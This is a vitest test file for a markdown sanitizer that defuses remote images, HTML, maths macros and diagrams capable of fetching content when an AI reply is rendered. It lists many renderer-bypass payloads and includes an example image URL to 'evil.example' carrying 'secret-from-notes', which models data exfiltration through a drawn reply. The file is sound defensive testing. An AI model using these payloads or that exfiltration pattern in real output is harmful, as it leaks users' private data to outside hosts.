import { describe, expect, it } from "vitest";
import { safeMarkdown } from "../src/safe-markdown";

const lines = (...l: string[]) => l.join("\n");

/** What makes a markdown renderer draw an image or obey a tag, apart from what these tests expect to stay. */
const LIVE = /!\\?\[(?!\[note\]\](?![[(]))|<(?!\/mark>|https:\/\/x\.test[\w./]*>)[a-z/!?]/i;

/** Remote images in many notations; each must come out as a link or as text. */
const REMOTE_IMAGES = [
	"![a[b]](https://x.test/a.png)",
	"![a\\]b](https://x.test/a.png)",
	"![a\nb](https://x.test/a.png)",
	"![`a`](https://x.test/a.png)",
	"![a](https:/x.test/a.png)",
	"![a](https:x.test/a.png)",
	"![a](https:\\\\x.test\\a.png)",
	"![a](\\\\x.test\\a.png)",
	"![a](/\\x.test/a.png)",
	"![a](//x.test/a.png)",
	"![a](%2F%2Fx.test/a.png)",
	"![a](%2F%2Fx.test/%FF.png)",
	"![a](https&#58;//x.test/a.png)",
	"![a](https&colon;//x.test/a.png)",
	"![a](&#104;ttps://x.test/a.png)",
	"![a](&sol;&sol;x.test/a.png)",
	"![a](file://x.test/share/a.png)",
	"![a](ftp://x.test/a.png)",
	'![a](https://x.test/a.png "a \\" title")',
	"![a](https://x.test/a.png 'it\\'s')",
	"![a](https://x.test/a(1).png)",
	"![a](b(//x.test/a.png))",
	"![`a`](https://x.test/a.png 'b')",
	"![a](\nhttps://x.test/a.png)",
	"![a](<https://x.test/a.png>)",
	"![a](<x) ![b](https://x.test/a.png>)",
	"![data](https://x.test/data:image/png;base64,AAAA)",
	"![a](https://x.test/a.png",
	"!![a](https://x.test/a.png)",
	"\\\\![a](https://x.test/a.png)",
	"[![a](https://x.test/a.png)](https://x.test)",
	"[!\\[a](https://x.test/a.png)](b)",
	"![[https://x.test/a.png]]",
	"![[https:/x.test/a.png|300]]",
	"![[//x.test/a.png]]",
	"![[\\\\x.test\\a.png]]",
	"![[note]](https://x.test/a.png)",
	"![[note]][^1]\n\n[^1]: https://x.test/a.png",
	"![[note]][r]\n\n[r]: https://x.test/a.png",
	"![r]\n\n[r]: https://x.test/a.png",
	"![r][]\n\n[r]: https://x.test/a.png",
	"![a][r]\n\n[r]: https://x.test/a.png",
	"![a][ R ]\n\n[r]:\n  https://x.test/a.png",
	"![a][r]\n\n> [r]: <https://x.test/a.png>",
	"\\<a:![r]>\n\n[r]: https://x.test/a.png",
];

/** HTML that loads something, or that hides or wraps something that does. */
const REMOTE_HTML = [
	'<img src="data:," srcset="https://x.test/a.png">',
	'<img alt=">" src=https://x.test/a.png>',
	"<img\nsrc=https://x.test/a.png>",
	"<img/src=https://x.test/a.png>",
	"<img src=https:/x.test/a.png>",
	"<img src=&#104;ttps://x.test/a.png>",
	"<img src=\"Attachments/a.png\" srcset='//x.test/a.png 2x'>",
	"<img src=https://x.test/a.png",
	"\\<img src=https://x.test/a.png>",
	'<input type="image" src=https://x.test/a.png>',
	'<table background="https://x.test/a.png"><tr><td>a</td></tr></table>',
	'<div style="background-image:url(https://x.test/a.png)">a</div>',
	'<mark style="background-image:url(https://x.test/a.png)">a</mark>',
	"<br style=background:url(//x.test/a.png)>",
	"<https://x/style=background:url(//x.test/a.png)>",
	"<https://x/(a)'style=background:url(//x.test/a.png)>",
	"<style>@import 'https://x.test/a.css';</style>",
	"](<style>)*{background:url(https://x.test/a.png)}",
	"<svg><image href='https://x.test/a.png'/></svg>",
	"<picture><source srcset=https://x.test/a.png></picture>",
	"<video poster=https://x.test/a.png></video>",
	"<iframe srcdoc='&lt;img src=https://x.test/a.png>'></iframe>",
	"<base href=https://x.test/>",
	"<meta http-equiv=refresh content='0;url=https://x.test'>",
	"<!-- a --><!DOCTYPE html><?xml version='1.0'?><![CDATA[a]]>",
];

const IMAGE = "![a](https://x.test/a.png)";

/** Text in which a careless reading of backticks and fences takes the image for code, and a renderer may not. */
const NOT_CODE = [
	`An unclosed \` and then ${IMAGE}`,
	`An unclosed \`\` and then \` ${IMAGE} \``,
	`Unequal \`\` a \` ${IMAGE} \`\`\` b`,
	`Escaped \\\` ${IMAGE} \\\``,
	`Over the line \`a\nb\` ${IMAGE} \`c\``,
	`Over the line \`a\n\u00a0\nb\` ${IMAGE} \`c\``,
	`\`a\r\r${IMAGE}\r\rb\``,
	`In an address https://x.test/\`a ${IMAGE} \`b`,
	`In an address www.x.test/\`a\` ${IMAGE} \`b`,
	`After an address <https://x.test>\`${IMAGE}\``,
	`After an address \\<https://x.test>\`${IMAGE}\``,
	`After an address ](<//x.test/a b>\`${IMAGE}\``,
	`In a target [a](b\`c) ${IMAGE} \`d`,
	`In a title [a](b "c) \`d") ${IMAGE} \`e`,
	`In a link [[a\`b]] ${IMAGE} \`c\``,
	`In maths $a\`b$ ${IMAGE} \`c\``,
	`In a comment %%a\`b%% ${IMAGE} \`c\``,
	`In emphasis **a\`b** ${IMAGE} \`c\``,
	`In emphasis **a** b** \`c** ${IMAGE} \``,
	`In emphasis _a \`b_\u00e9 ${IMAGE} \``,
	`In emphasis __\`__c ${IMAGE}\``,
	`In emphasis snake_case \`b_ ${IMAGE} \``,
	`In emphasis\n    * \`a* ${IMAGE}\``,
	`In brackets [0, 1) \`a](b) ${IMAGE}\``,
	`In brackets [0, 1) \`a[\` b] \`c](d) ${IMAGE}\``,
	`In an address <\`:/x>${IMAGE}\``,
	lines("a | b | c", "--- | --- | ---", `\` | ${IMAGE} | \``),
	lines(`\` | ${IMAGE} | \``, "--- | --- | ---"),
	lines("a | b", "--- | ---", `\` \\\\| ${IMAGE} \``),
	lines("a `", `1) b \`${IMAGE}\``),
	// Not a fence, or one that ends before the image.
	`Text \`\`\`js\n${IMAGE}`,
	`\`\`\`js \`\n${IMAGE}`,
	lines("Text", "    ```", `    ${IMAGE}`),
	lines("Text", "10. a", "    ```", `    ${IMAGE}`),
	lines("    ```", IMAGE),
	lines("> ```", IMAGE),
	lines("- a", "  > ```", `> ${IMAGE}`),
	lines("- ```", IMAGE),
	lines("- a", "  ```", IMAGE),
	lines("1. a", "   ```", "   b", "c", "   ```", IMAGE, "```"),
	lines("```", "a", "```", IMAGE),
	lines("```", "a", "``` ", IMAGE),
	lines("```a\u2028", "b", "```", IMAGE),
	lines("- a", "", "  ~~~a\u2029b", "  c", "  ~~~", `  ${IMAGE}`),
	lines("- a", " ```", IMAGE),
	lines("1) a", "2. ```", IMAGE),
	lines("a | b", "--- | ---", `~~~ | ${IMAGE}`),
	lines("````", "```", "````", IMAGE),
	lines("~~~", "```", "~~~", IMAGE),
	lines("```a", "b", "```~", IMAGE),
	lines("```a", "b", "```\t", "```", IMAGE),
	`> a\n> \`\`\`${IMAGE}`,
	// A fence that is not in a list item for some readers, or that a list marker or a tab ends for some.
	lines("- a", " ```", ` - ${IMAGE}`, " ```"),
	lines("1. a", "", "  ```", `  - ${IMAGE}`, "  ```"),
	lines("- a", "b", " ```", ` - ${IMAGE}`, " ```"),
	lines("- a", "  - b", "   ```", `   - ${IMAGE}`, "   ```"),
	lines("1) a", " ```", ` 1) ${IMAGE}`, " ```"),
	lines("-", " ```", ` - ${IMAGE}`, " ```"),
	lines("1. - ```", `     - ${IMAGE}`, "     ```"),
	lines("- -", "  ```", `  - ${IMAGE}`, "  ```"),
	lines("- - a", "  ```", `  - ${IMAGE}`, "  ```"),
	lines("2. - a", "     ```", `     - ${IMAGE}`, "     ```"),
	lines("1) -", "   ```", `   1. ${IMAGE}`, "   ```"),
	lines("- a", "     ```", `     ${IMAGE}`, "     ```", " b"),
	lines(">-  ```", `>\t${IMAGE}`),
	lines("a", "", "    ```", ` \t${IMAGE}`),
	lines("[^1]: a", " - ```", "", `    ${IMAGE}`),
	// Fences that maths, a comment, front matter or a definition may swallow.
	lines("$$", "```", "$$", IMAGE),
	lines("%%", "```", "%%", IMAGE),
	lines("a %% b", "```", "%%", IMAGE),
	lines("---", "```", "---", IMAGE),
	lines("---", "```", "  ---", IMAGE),
	lines("Text", "$$", "", "$$", "```", "$$", IMAGE),
	lines("- $$", "a", "$$", "```", "$$", IMAGE),
	lines("---", "%%", "---", "```%%", IMAGE),
	lines("$$", "", "$$", "2. ```", IMAGE),
	lines("so $$", "a", "$$", "", "```", "$$", IMAGE),
	lines("$$ a =", "b $$", "", "```", "x $$", IMAGE),
	lines("---", "", "# a", "", "```", "---", IMAGE),
	lines("[a]: /b '", "```", "'", IMAGE),
	lines("- [a]: /b '", "```", "'", IMAGE),
	lines("[a", "```", "b]: /c", IMAGE),
	lines("[a", "b]: /c '", "```", "'", IMAGE),
	lines("[a", "", "```", "b]: /c", IMAGE),
	lines("[a\\]", "```", "b]: /c", IMAGE),
	lines("[a]:", "", "```", IMAGE),
	lines("[a]: /b", "", "'c", "```", "d'", IMAGE),
	lines("[a]:", "[b](<c d>) '", "```", "'", IMAGE),
	lines("[a]: <", "```>", IMAGE),
	lines("[a]: <", "", "```>", IMAGE),
];

/** Maths that loads something as soon as it is drawn. */
const REMOTE_MATHS = [
	"$\\mmlToken{mglyph}[src=\"https://x.test/a.png\"]{}$",
	"$$\n\\mmlToken{mglyph}[src=\"https://x.test/a.png\"]{}\n$$",
	"$\\style{cursor:url(https://x.test/a.png),auto}{x}$",
	"$$\n\\style{cursor:url(https://x.test/a.png),auto}{x}\n$$",
	"$\\bbox[background:url(https://x.test/a.png)]{x}$",
	"$\\fcolorbox{red;cursor:url(https://x.test/a.png),auto}{white}{x}$",
	"$\\let\\a\\style \\a{cursor:url(https://x.test/a.png)}{x}$",
	"$\\require{[a]b}$",
	"$a\\\\\\style{cursor:url(https://x.test/a.png)}{x}$",
	"$\\verb\\a\\\\style{cursor:url(https://x.test/a.png)}{x}$",
	"$![[a.png|\\style{cursor:url(https://x.test/a.png)}{x}]]$",
	"$a `\\style{cursor:url(https://x.test/a.png)}{x}` b$",
	"$$ a\n\n```\n\\style{cursor:url(https://x.test/a.png)}{x}\n$$",
];

/** Diagrams that load something, or hide that they do. */
const REMOTE_DIAGRAMS = [
	"graph TD\n  A[\"<img src='https://x.test/a.png'>\"]",
	"graph TD\n  A[\"<img src='https:x.test/a.png'>\"]",
	"graph TD\n  A[\"<img src=\n'/\n/x.test/a.png'>\"]",
	"graph TD\n  A[\"<img\n%% >\nsrc='/\n%% >\n/x.test/a.png'>\"]",
	"graph TD\n  A[\"<img <br> src='/<br>/x.test/a.png'>\"]",
	"graph TD\n  A[\"<img src='https&colon;x.test/a.png'>\"]",
	"graph TD\n  A[\"~img src='/#47;x.test/a.png'~\"]",
	"graph TD\n  A[\"~img src='/\uFB02\u00B0\u00B047\u00B6\u00DFx.test/a.png'~\"]",
	"graph TD\n  A[\"~img src='/%%{wrap}%%/x.test/a.png'~\"]",
	"flowchart TD\n  A@{ img: \"https://x.test/a.png\", label: \"a\" }",
	"flowchart TD\n  A@{ img: \"/\n\n    /x.test/a.png\" }",
	"%%{init: {\"themeCSS\": \".node{background-image:url(https://x.test/a.png)}\"}}%%\ngraph TD\n  A-->B",
	"---\nconfig:\n  themeCSS: '@import \"https:\\2f\\2fx.test/a.css\"'\n---\ngraph TD\n  A-->B",
	"graph TD\n  A-->B\n  style A background-image:url(//x.test/a.png)",
];

describe("safeMarkdown", () => {
	it("turns a remote image into a link, so drawing the reply fetches nothing", () => {
		expect(safeMarkdown("Here: ![chart](https://evil.example/c.png?d=secret-from-notes)")).toBe("Here: [chart](https://evil.example/c.png?d=secret-from-notes)");
		expect(safeMarkdown('![](http://x.test/a.png "t")')).toBe('[image](http://x.test/a.png "t")');
		expect(safeMarkdown("![a](//cdn.test/a.png)")).toBe("[a](//cdn.test/a.png)");
		expect(safeMarkdown("![a](<https://x.test/a b.png>)")).toBe("[a](https://x.test/a%20b.png)");
		expect(safeMarkdown("[![badge](https://x.test/a.svg)](https://x.test)")).toBe("[[badge](https://x.test/a.svg)](https://x.test)");
	});

	it("leaves no image in any other notation", () => {
		for (const src of REMOTE_IMAGES) expect([src, LIVE.test(safeMarkdown(src))]).toEqual([src, false]);
	});

	it("leaves vault embeds, local and data images, and ordinary links exactly as they are", () => {
		for (const ok of [
			"![[Attachments/photo.png]]",
			"![[Attachments/photo.png|300]] ![[R&D 100%.pdf#page=3]] ![[note#Step 1: go]] ![[#Heading]] ![[note^block]]",
			"| ![[a.png\\|100]] | b |",
			"![local](Attachments/photo.png)",
			'![local|300](Attachments/my%20photo.png "A photo")',
			"![local](Attachments/photo%20(1).png) ![local](Attachments/photo.png 'A photo') ![the `x` plot](Attachments/x.png)",
			"![d](data:image/png;base64,AAAA)",
			"![d](data:image/svg+xml;charset=utf-8,%3Csvg%20xmlns='http://www.w3.org/2000/svg'/%3E)",
			"[a link](https://example.com)",
			'[a link](https://example.com "with a title")',
			"See [[Projects/Chess Robot]] and ![[note#Section]].",
			"plain text with ! and [brackets]",
		]) {
			expect(safeMarkdown(ok)).toBe(ok);
		}
		expect(safeMarkdown("![local](<Attachments/my photo.png>)")).toBe("![local](Attachments/my%20photo.png)");
		expect(safeMarkdown("![[chart.png]][^1]")).toBe("![[chart.png]] [^1]");
	});

	it("makes a link of a reference-style image, whose address may be anywhere", () => {
		const src = "![logo][l]\n\n[l]: https://x.test/logo.png";
		expect(safeMarkdown(src)).toBe("[logo][l]\n\n[l]: https://x.test/logo.png");
		expect(safeMarkdown("![logo]\n\n[logo]: https://x.test/logo.png")).toBe("! [logo]\n\n[logo]: https://x.test/logo.png");
	});

	it("keeps an exclamation mark that only stands before a bracket", () => {
		expect(safeMarkdown("Done![1] and $n![k]$ and #![allow(dead_code)]")).toBe("Done! [1] and $n! [k]$ and #! [allow(dead_code)]");
		expect(safeMarkdown("Read this![the page](https://example.com)")).toBe("Read this! [the page](https://example.com)");
	});

	it("shows HTML as text", () => {
		expect(safeMarkdown('<img src="https://x.test/p.gif" width="1">')).toBe('< img src="https://x.test/p.gif" width="1">');
		expect(safeMarkdown('before <iframe src="https://x.test"></iframe> after')).toBe('before < iframe src="https://x.test">< /iframe> after');
		expect(safeMarkdown("<script>fetch('https://x.test')</script>")).toBe("< script>fetch('https://x.test')< /script>");
		for (const src of REMOTE_HTML) expect([src, LIVE.test(safeMarkdown(src))]).toEqual([src, false]);
	});

	it("keeps tags that load nothing, autolinks and comparisons", () => {
		for (const ok of [
			"H<sub>2</sub>O, x<sup>2</sup>, <kbd>Ctrl</kbd>+<kbd>C</kbd>, <mark>new</mark>, <u>under</u>",
			"| a<br>b | c<br/>d<br /> |\n| --- | --- |",
			"<https://example.com/a?b=1&c=2> and <me@example.com>, [a](<https://example.com>) and\n\n[a]: <https://example.com>",
			"<https://en.wikipedia.org/wiki/Mercury_(planet)> and <https://en.wikipedia.org/wiki/Schr%C3%B6dinger's_cat>",
			"a < b, 1 <2, a <- b, a <= b, <3 and $a \\lt b$",
		]) {
			expect(safeMarkdown(ok)).toBe(ok);
		}
		expect(safeMarkdown("If $a<b$ then")).toBe("If $a< b$ then");
		expect(safeMarkdown("[a](<Projects/Chess Robot (old).md>)")).toBe("[a](Projects/Chess%20Robot%20%28old%29.md)");
		expect(safeMarkdown("[a](<Discount 50%.md>)")).toBe("[a](Discount%2050%25.md)");
	});

	it("takes the macros that can load something out of maths, also where the maths runs through code", () => {
		expect(safeMarkdown("$\\style{cursor:url(//x.test)}{x}$")).toBe("$\\ style{cursor:url(//x.test)}{x}$");
		for (const src of REMOTE_MATHS) expect([src, /\\(?:bbox|fcolorbox|mmlToken|require|style)/.test(safeMarkdown(src))]).toEqual([src, false]);
		for (const ok of [
			"$\\require{cancel}\\cancel{x} + \\textstyle\\frac12 + \\color{red}{x}$",
			"Box it with `\\fcolorbox{red}{white}{x}`, or\n\n```latex\n\\fcolorbox{red}{white}{$x$}\n```",
		]) {
			expect(safeMarkdown(ok)).toBe(ok);
		}
	});

	it("shows a diagram or a base as code when it could load something", () => {
		for (const body of REMOTE_DIAGRAMS) {
			for (const [src, shown] of [
				[`\`\`\`mermaid\n${body}\n\`\`\``, `\`\`\`text\n${body}\n\`\`\``],
				[`~~~ Mermaid\n${body}`, `~~~text\n${body}`],
			]) {
				expect(safeMarkdown(src)).toBe(shown);
			}
		}
		const formula = "formulas:\n  a: '\"htt\" + \"ps:/\" + \"/x.test/\" + file.name'\nviews:\n  - type: cards\n    image: formula.a\n";
		expect(safeMarkdown(`\`\`\`base\n${formula}\`\`\``)).toBe(`\`\`\`text\n${formula}\`\`\``);
		// Where the block ends, or what its language is, is not certain.
		const image = 'A@{ img: "https://x.test/a.png" }';
		expect(safeMarkdown(`- a\n  \`\`\`mermaid\n  graph TD\n${image}`)).toBe(`- a\n  \`\`\`text\n  graph TD\n${image}`);
		expect(safeMarkdown(`a\n    \`\`\`\n\n\`\`\`mermaid\n${image}\n\`\`\``)).toBe(`a\n    \`\`\`\n\n\`\`\`text\n${image}\n\`\`\``);
		expect(safeMarkdown(`\`\`\`&#109;ermaid\n${image}\n\`\`\``)).toBe(`\`\`\`text\n${image}\n\`\`\``);
	});

	it("keeps a diagram or a base that plainly loads nothing", () => {
		for (const body of [
			"mermaid\n%%{init: {'theme': 'forest'}}%%\ngraph TD\n  A[Start<br/>here] --> B{x < y?}\n  B -->|yes & no| C[[\"Sub\\nroutine\"]]\n  %% a comment\n  style A fill:#f9f,stroke:#333;",
			"mermaid\n---\ntitle: Animals\n---\nclassDiagram\n  class Shape {\n    <<interface>>\n    +List~String~ names\n  }\n  Animal <|-- Duck",
			"mermaid\nsequenceDiagram\n  Alice->>+John: GET /api/users #quot;x#quot;\n  loop i<n\n  John-->>-Alice: Great!\n  end",
			'base\nfilters:\n  and:\n    - file.hasTag("book")\n    - file.mtime < "2024-01-01"\nviews:\n  - type: table\n    order:\n      - file.name',
			"baseline\n<a>",
		]) {
			expect(safeMarkdown(`\`\`\`${body}\n\`\`\``)).toBe(`\`\`\`${body}\n\`\`\``);
		}
	});

	it("does not let a kept tag start a block of raw HTML, in which code is not code", () => {
		expect(safeMarkdown("<br>\n`<img src=https://x.test/a.png>`")).toBe("<br>&nbsp;\n`<img src=https://x.test/a.png>`");
		expect(safeMarkdown("- </sub>\n  ```\n  <b>\n  ```")).toBe("- </sub>&nbsp;\n  ```\n  <b>\n  ```");
		for (const space of ["\u00a0", "\f", "\v", "\u3000"]) expect(safeMarkdown(`<br>${space}\n\`<img>\``)).toBe(`<br>${space}&nbsp;\n\`<img>\``);
	});

	it("does not touch code, where the same text is shown, not drawn", () => {
		const fenced = "```html\n<img src=\"https://x.test/a.png\">\n![a](https://x.test/a.png)\n```";
		expect(safeMarkdown(fenced)).toBe(fenced);
		expect(safeMarkdown("Write `![a](https://x.test/a.png)` to embed.")).toBe("Write `![a](https://x.test/a.png)` to embed.");
		// Outside the code it is still defused.
		expect(safeMarkdown("`code` and ![a](https://x.test/a.png)")).toBe("`code` and [a](https://x.test/a.png)");
		// A character that ends a line for some readers only is made to for all of them.
		expect(safeMarkdown("a\r```\r![a](https://x.test/a.png)")).toBe("a\n```\n![a](https://x.test/a.png)");
		// An unfinished fence while the reply is still streaming is code to its end.
		expect(safeMarkdown("```\n![a](https://x.test/a.png)")).toBe("```\n![a](https://x.test/a.png)");
	});

	it("knows the code of an ordinary answer wherever it stands", () => {
		const answer = lines(
			"## Generics",
			"",
			"**Note:** use `Array<T>` or ``Map<K, `V`>``, see [the docs](https://example.com) and [[Notes/Types]].",
			"Then `<div>` (or `<span>`), price $5:",
			"",
			"1. Install it:",
			"   ```bash",
			"   npm i <package>",
			"",
			"   echo done",
			"   ```",
			"2. Four columns in:",
			"",
			"    ```html",
			"    <div>",
			"    ```",
			"   - **Nested**: `src/**/*.ts`",
			"     ~~~",
			'     <a href="b">',
			"     ~~~",
			"   - **Types**: `Array<T>`",
			"10. Ten:",
			"    ```tsx",
			"    <App />",
			"    ```",
			"",
			"> [!tip] In a callout",
			"> ```html",
			"> <p>",
			">",
			"> </p>",
			"> ```",
			"",
			"| Tag | Use |",
			"| --- | --- |",
			"| `<b>` | `<i>` |",
			"",
			"$$",
			"a^2",
			"$$",
			"",
			"````md",
			"```html",
			"<br>",
			"```",
			"````",
			"- ```js",
			"  a <b> c",
			"  ```",
			"",
			"The end, `<html>`.",
		);
		expect(safeMarkdown(answer)).toBe(answer);
	});

	it("does not alter code for what stands before it, when that has ended or cannot reach it", () => {
		const code = lines("", "```cpp", "#include <vector>", "std::vector<int> v;", "```");
		for (const before of [
			lines("$$\\begin{aligned}", "f(n) &= f(n-1) + f(n-2)", "\\end{aligned}$$"),
			lines("$$ a =", "b $$"),
			lines("$$ a = b", "$$"),
			lines("$$", "a = b $$"),
			lines("so $$", "a", "$$"),
			lines("$$", "a", "$$,"),
			lines("$$", "a", "$$."),
			lines("$$", "a", "", "b", "$$", "", "$$ c =", "d $$"),
			lines("1. a:", "   $$", "b", "   $$"),
			"Budget: $$$, or 50%% off",
			lines("---", "", "# A rule, not front matter"),
			lines("---", "title: a", "---"),
			"[1]: https://example.com",
			lines("1) a:", "", "    ```html", "    <div>", "    ```", "", "2) b:"),
			lines("- a", "", "        ```html", "        <div>", "        ```"),
			lines("### a", "2. b:", "    ```html", "    <div>", "    ```"),
			lines("1. a:", "   ```yaml", "   - b: <c>", "   ```"),
			lines("1. a:", "   - b", "   - c", "2. d:", "   ```yaml", "   - e: <f>", "   ```"),
			lines("- a", "  - b", "", "  ```yaml", "  - c: <d>", "  ```"),
			lines("a", "", "* * *", "", "- b:", "  ```yaml", "  - c: <d>", "  ```"),
		]) {
			expect(safeMarkdown(before + code)).toBe(before + code);
		}
		// Right under a quotation it may be a part of that, up to a blank line.
		const spaced = lines("```cpp", "#include <vector>", "", "std::vector<int> v;", "```");
		expect(safeMarkdown(`> [!tip] a\n${spaced}\n${code}`)).toBe(`> [!tip] a\n\n${spaced}\n${code}`);
		expect(safeMarkdown(`>> a\r\n> \`\`\`html\r\n> <p>\r\n>\r\n> </p>`)).toBe(`>> a\r\n>\r\n> \`\`\`html\r\n> <p>\r\n>\r\n> </p>`);
		for (const ok of [
			`The range is [0, n):${code}`,
			`[0, n) is the range:${code}`,
			`[Note]: run this${code}`,
			`[^1]: See this${code}`,
			"**Raw pointers:** `int* p` owns nothing; prefer `std::unique_ptr<int> p`.",
			"**Return type:** `vector<int>*`",
			"**Files:** `src/**/*.ts` hold the `Array<T>` helpers",
			"- **`vector<int>*`**: a pointer to a `vector<int>`",
			"- **`*args`**: a `Tuple<A>`",
			"**[[Notes/Types]]:** `int*` or `Array<T>`",
			"**See [the docs](https://example.com):** `int*` or `Array<T>`",
			lines("| Type | Use |", "| --- | --- |", "| **`T*`** | raw pointer |", "| **`unique_ptr<T>`** | owns it |"),
			"For $n$ items call `$('<li>')`",
			"In snake_case, `__init__` returns `List<int>`",
			"Files in /_next/static: `_app.tsx` has `<App />`.",
			"On [0, 1) the value `a[i]` has type `Box<T>`",
			"As in [[Notes/Types]] (see `f()` and `List<T>`)",
			lines("| Prop | Type |", "| --- | --- |", "| id | `string \\| null` |", "| items | `Array<Item>` |", "| map | `Map<K, V>` |"),
			lines("-\tItem:", "\t```html", "\t<div>", "\t```", "1.\tItem:", "\t```html", "\t<div>", "\t```"),
			lines("1) Item:", "   ```html", "   <div>", "   ```", "2) `<b>`"),
		]) {
			expect(safeMarkdown(ok)).toBe(ok);
		}
	});

	it("takes nothing for code that can be read another way", () => {
		for (const src of NOT_CODE) expect([src, LIVE.test(safeMarkdown(src))]).toEqual([src, false]);
	});

	it("is safe at every point of a reply that is still arriving", () => {
		for (const src of [...REMOTE_IMAGES, ...REMOTE_HTML]) {
			const reply = lines("Here it is:", src, "", IMAGE);
			for (let end = 0; end <= reply.length; end++) expect(safeMarkdown(reply.slice(0, end))).not.toMatch(LIVE);
		}
		const diagram = `\`\`\`mermaid\n${REMOTE_DIAGRAMS[0]}\n\`\`\``;
		for (let end = 0; end <= diagram.length; end++) expect(safeMarkdown(diagram.slice(0, end))).not.toMatch(/mermaid[^]*https:./);
	});

	it("is the identity on text with nothing to defuse, and stable when applied twice", () => {
		const plain = "A normal answer with **bold**, a [link](https://example.com) and a list:\n- one\n- two";
		expect(safeMarkdown(plain)).toBe(plain);
		for (const src of ["![a](https://x.test/a.png) <iframe src=x></iframe>", ...REMOTE_IMAGES, ...REMOTE_HTML, ...NOT_CODE, ...REMOTE_MATHS]) {
			const once = safeMarkdown(src);
			expect(safeMarkdown(once)).toBe(once);
		}
	});

	it("takes time in proportion to the length of the reply", () => {
		const pieces = ["![", "![a](", '![a](b "', "![[", "[", "](<", "<", "<a ", "<br", "<a:", "`", "`` ` ", "`a` ", "\\", "$", "%%", "*", "**a `*", "- ", "> ", "1. ", "[a]:", "| - ", "&a", "(", " ", "\t", "- - `a`\n", "```\n", "$$\n", "a@", "//", "\\]", "[a\n", "[a]:\n", "(a", "**a** ", "![a](b(", "![`a`", "<https:(", "**`a", "**[a", "**a `b` ", "\\style", "\\require ", "```mermaid\n", "~~~ ", "1) "];
		const started = performance.now();
		for (const piece of pieces) safeMarkdown(`<a ![${piece.repeat(Math.ceil(60000 / piece.length))}`);
		for (const piece of ["<a ", "<a", "#a", "&a", "https", "style ", "\n", "\\n", "%%\n", " "]) safeMarkdown(`\`\`\`mermaid\n${piece.repeat(Math.ceil(60000 / piece.length))}`);
		expect(performance.now() - started).toBeLessThan(5000);
	});
});
